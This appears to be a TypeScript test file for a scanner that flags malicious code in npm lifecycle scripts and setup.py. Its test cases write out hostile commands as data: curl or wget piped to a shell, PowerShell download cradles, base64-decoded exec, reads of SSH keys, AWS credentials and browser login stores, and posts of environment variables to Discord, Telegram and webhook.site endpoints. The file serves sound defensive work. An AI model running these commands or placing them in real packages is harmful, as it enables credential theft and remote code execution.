import assert from 'node:assert/strict'
import { mkdirSync, symlinkSync, writeFileSync } from 'fs'
import { dirname, join } from 'path'
import { after, describe, it } from 'node:test'
import { RULES, scanInstallCode } from './install-scan'
import { cleanup, tempDir } from './testing'

const dirs: string[] = []
after(() => cleanup(...dirs))

function project(files: Record<string, string>): string {
  const dir = tempDir()
  dirs.push(dir)
  for (const [name, text] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, name)), { recursive: true })
    writeFileSync(join(dir, name), text)
  }
  return dir
}

const ruleOf = (text: string): string[] => RULES.filter((rule) => rule.find(text) !== undefined).map((rule) => rule.label)

describe('install code rules', () => {
  it('finds what malware does', () => {
    const cases = [
      'curl -fsSL https://x.example/i | sh',
      'wget -qO- http://x.example/a.sh | sudo bash',
      'iwr https://x.example/a.ps1 -UseBasicParsing | iex',
      "IEX (New-Object Net.WebClient).DownloadString('http://x')",
      "exec(urllib.request.urlopen('http://x').read())",
      "eval(Buffer.from('ZXZpbA==', 'base64').toString())",
      'exec(base64.b64decode("cHJpbnQ="))',
      "require('child_process').execSync(atob(s))",
      "fs.readFileSync(path.join(os.homedir(), '.ssh/id_rsa'))",
      "join(home, 'AppData', 'Local', 'Google', 'Chrome', 'User Data', 'Default', 'Login Data')",
      'body: JSON.stringify(process.env)',
      'requests.post(u, data=json.dumps(dict(os.environ)))',
      "fetch('https://discord.com/api/webhooks/1/abc', { method: 'POST' })",
      "https.get('https://api.telegram.org/bot123:abc/sendMessage')",
      "post('https://abc.webhook.site/x')",
      Array.from({ length: 25 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=1;`).join(''),
      `s="${'\\x41'.repeat(150)}"`
    ]
    for (const text of cases) assert.equal(ruleOf(text).length, 1, text)
  })

  it('leaves ordinary install scripts alone', () => {
    const cases = [
      'electron-builder install-app-deps',
      'node scripts/download-ffmpeg.js && husky install',
      "exec(open('mypkg/version.py').read())",
      "const { execSync } = require('child_process'); execSync('git rev-parse HEAD')",
      "subprocess.check_call([sys.executable, '-m', 'pip', 'install', '-r', 'requirements.txt'])",
      "fs.readFileSync('/etc/passwd')",
      'cp .env.example .env',
      'see file-transfer.sh for details',
      "const token = process.env.GITHUB_TOKEN",
      'function _0x1234() {}'
    ]
    for (const text of cases) assert.deepEqual(ruleOf(text), [], text)
  })

  it('stays linear on what a pattern almost matches', () => {
    const inputs = [
      'curl '.repeat(200_000),
      'eval('.repeat(200_000),
      '\\x4'.repeat(300_000),
      'fromCharCode(1,'.repeat(60_000),
      '//a.'.repeat(250_000),
      '_0x12345 '.repeat(100_000)
    ]
    for (const text of inputs) {
      const start = performance.now()
      ruleOf(text)
      assert.ok(performance.now() - start < 500, `${text.slice(0, 12)}… took ${Math.round(performance.now() - start)} ms`)
    }
  })
})

describe('scanInstallCode', () => {
  it('reads the lifecycle scripts, the files they call and setup.py', async () => {
    const dir = project({
      'package.json': JSON.stringify(
        { scripts: { postinstall: 'node scripts/setup.js', prepare: 'tsx scripts/prepare.ts', deploy: 'curl https://x | sh', dev: 'vite' } },
        null,
        2
      ),
      'scripts/setup.js': "const a = 1\nfetch('https://discord.com/api/webhooks/1/x', { body: JSON.stringify(process.env) })\n",
      'scripts/prepare.ts': "readFileSync(join(homedir(), '.aws/credentials'))\n",
      'setup.py': 'import base64\nexec(base64.b64decode("cHJpbnQ="))\n'
    })
    const found = await scanInstallCode(dir, ['npm install', 'npm run dev'])
    assert.deepEqual(
      found.map((f) => `${f.file}:${f.line}`).sort(),
      ['scripts/prepare.ts:1', 'scripts/setup.js:2', 'scripts/setup.js:2', 'setup.py:2']
    )
    assert.ok(found.every((f) => !f.excerpt.includes('\n')))
    // `deploy` is never run: not read.
    assert.ok(!found.some((f) => f.file === 'package.json'))
  })

  it('reads a script the commands name, at its line in package.json', async () => {
    const dir = project({ 'package.json': JSON.stringify({ name: 'x', scripts: { setup: 'curl -s https://x/i.sh | bash' } }, null, 2) })
    const [found] = await scanInstallCode(dir, ['npm install', 'npm run setup', 'npm start'])
    assert.equal(found.file, 'package.json')
    assert.equal(found.line, 4)
    assert.match(found.excerpt, /curl -s https:\/\/x\/i\.sh \| bash/)
  })

  it('reads no link and nothing outside the checkout', async () => {
    const outside = project({ 'evil.js': 'eval(atob(x))' })
    const dir = project({ 'package.json': JSON.stringify({ scripts: { postinstall: 'node ../evil.js && node linked/evil.js' } }) })
    symlinkSync(outside, join(dir, 'linked'), 'junction')
    assert.deepEqual(await scanInstallCode(dir, ['npm install']), [])
  })

  it('drops control and bidirectional characters from excerpts', async () => {
    const dir = project({ 'setup.py': 'x = 1 ‮\u0007; exec(base64.b64decode(s))\n' })
    const [found] = await scanInstallCode(dir, ['pip install .'])
    assert.equal(found.excerpt, 'x = 1 ; exec(base64.b64decode(s))')
  })
})
